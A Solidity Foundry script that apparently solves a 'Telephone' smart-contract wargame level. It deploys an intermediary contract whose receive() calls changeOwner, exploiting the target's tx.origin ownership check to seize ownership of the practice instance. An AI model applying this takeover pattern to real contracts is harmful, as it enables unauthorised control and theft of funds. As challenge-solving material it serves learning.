// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface ITelephone {
    function changeOwner(address _owner) external;
}

contract TelephoneSolve is Script {
    function run(address instance) external {
        uint256 pk = vm.envUint("PRIVATE_KEY");

        vm.startBroadcast(pk);
        TelephoneAttack atk = new TelephoneAttack(instance);
        (bool ok,) = address(atk).call{value: 0.0001 ether}("");
        require(ok);
        vm.stopBroadcast();
    }
}

contract TelephoneAttack {
    ITelephone public target;

    constructor(address _target) {
        target = ITelephone(_target);
    }

    receive() external payable {
        target.changeOwner(msg.sender);
    }
}
